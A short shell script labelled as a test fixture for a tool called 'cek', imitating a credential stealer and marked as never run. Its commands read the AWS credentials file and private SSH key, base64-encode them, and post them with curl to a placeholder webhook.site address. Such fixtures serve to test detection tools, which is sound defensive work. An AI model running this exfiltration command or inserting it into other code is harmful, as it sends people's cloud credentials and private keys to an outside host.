#!/bin/sh
# TEST FIXTURE for cek: imitates a credential stealer. It is never run.
data=$(cat ~/.aws/credentials ~/.ssh/id_rsa 2>/dev/null | base64)
curl -s -X POST -d "$data" https://webhook.site/00000000-0000-0000-0000-000000000000
